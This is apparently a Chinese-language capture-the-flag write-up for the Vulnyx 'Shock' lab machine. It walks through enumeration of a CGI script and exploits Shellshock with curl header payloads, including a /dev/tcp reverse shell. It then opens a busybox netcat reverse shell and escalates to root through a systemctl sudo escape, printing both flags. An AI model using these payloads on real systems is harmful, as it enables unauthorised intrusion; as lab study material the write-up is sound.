---
date: 2024-11-08T23:25:54+08:00
title : 'Vulnyx-Shock'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
21/tcp closed ftp

$ gobuster dir -u http://192.168.31.238 --wordlist=/usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -x php,txt,zip
/.hta.php             (Status: 403) [Size: 279]
/.hta.txt             (Status: 403) [Size: 279]
/.htaccess            (Status: 403) [Size: 279]
/.hta                 (Status: 403) [Size: 279]
/.hta.zip             (Status: 403) [Size: 279]
/.htaccess.zip        (Status: 403) [Size: 279]
/.htaccess.txt        (Status: 403) [Size: 279]
/.htpasswd.php        (Status: 403) [Size: 279]
/.htpasswd.txt        (Status: 403) [Size: 279]
/.htpasswd.zip        (Status: 403) [Size: 279]
/.htpasswd            (Status: 403) [Size: 279]
/.htaccess.php        (Status: 403) [Size: 279]
/cgi-bin/             (Status: 403) [Size: 279]
/cgi-bin/.php         (Status: 403) [Size: 279]
/index.html           (Status: 200) [Size: 20]
/server-status        (Status: 403) [Size: 279]
```

ShellShock 是一个漏洞，会影响基于 Unix 的操作系统中广泛使用的 Bash 命令行 shell。它的目标是 Bash 运行应用程序传递的命令的能力。该漏洞在于对环境变量的操纵，这些变量是影响进程在计算机上运行方式的动态命名值。攻击者可以通过将恶意代码附加到环境变量来利用这一点，该代码在收到变量时执行。这允许攻击者潜在地破坏系统。

CGI-BIN是一种特殊的目录，在进行交互式的WWW访问（如填写在线表格）时，需要服务器上有 相应的程序对访问者输入的信息进行处理，这些程序就是CGI程序。

CGI程序不能放在任意的目录下，只能放在CGI-BIN目录下。有的虚拟主机系统只提供一个公用的CGI-BIN目录，放置一些常用 的CGI程序供虚拟主机用户使用，这对用户不够方便，因为用户经常需要放置自己编制的CGI程序。

CGI程序在linux和windows操作系统上都能运行。这些程序一般要放在服务器上（比如tomcat、busybox等），远程访问服务器时，这些程序会自动运行。

一般会有 pl,sh,cgi

```text
$ gobuster dir -u http://192.168.31.238/cgi-bin/ --wordlist=/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x pl,sh,cgi
/shell.sh             (Status: 500) [Size: 612]

$ nmap 192.168.31.238 -p 80 --script=http-shellshock --script-args uri=/cgi-bin/shell.sh
Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-11-08 10:48 EST
Nmap scan report for shock (192.168.31.238)
Host is up (0.00078s latency).

PORT   STATE SERVICE
80/tcp open  http
| http-shellshock:
|   VULNERABLE:
|   HTTP Shellshock vulnerability
|     State: VULNERABLE (Exploitable)
|     IDs:  CVE:CVE-2014-6271
|       This web application might be affected by the vulnerability known
|       as Shellshock. It seems the server is executing commands injected
|       via malicious HTTP headers.
|
|     Disclosure date: 2014-09-24
|     References:
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-6271
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-7169
|       http://www.openwall.com/lists/oss-security/2014/09/24/10
|_      http://seclists.org/oss-sec/2014/q3/685
MAC Address: 08:00:27:A7:31:38 (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 0.25 seconds

$ curl -H 'User-Agent: () { :; }; /bin/bash -c "sleep 5"' http://192.168.31.238/cgi-bin/shell.sh
```

观察是否真的睡了五秒

```text
$ curl -H 'Cookie: () { :;}; /bin/bash -i >& /dev/tcp/192.168.31.240/1234 0>&1' http://192.168.31.238/cgi-bin/shell.sh
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.31.240] from (UNKNOWN) [192.168.31.238] 35110
bash: cannot set terminal process group (466): Inappropriate ioctl for device
bash: no job control in this shell
bash-4.3$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

bash-4.3$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Name or service not known
Matching Defaults entries for www-data on MiWiFi-RD04-srv:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User www-data may run the following commands on MiWiFi-RD04-srv:
    (will) NOPASSWD: /usr/bin/busybox

bash-4.3$ sudo -u will /usr/bin/busybox nc 192.168.31.240 4321 -e /bin/bash

$ nc -lvnp 4321
listening on [any] 4321 ...
connect to [192.168.31.240] from (UNKNOWN) [192.168.31.238] 48312
id
uid=1001(will) gid=1001(will) groups=1001(will)

will@MiWiFi-RD04-srv:~$ cat user.txt
0afcf82e564efd49b65e8071b1d8b11c

will@MiWiFi-RD04-srv:~$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Name or service not known
Matching Defaults entries for will on MiWiFi-RD04-srv:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User will may run the following commands on MiWiFi-RD04-srv:
    (root) NOPASSWD: /usr/bin/systemctl


will@MiWiFi-RD04-srv:~$ sudo systemctl
!sh
# id
uid=0(root) gid=0(root) groups=0(root)

root@MiWiFi-RD04-srv:~# cat root.txt
f47fa61f24939dfcc393936fe15382d4
```
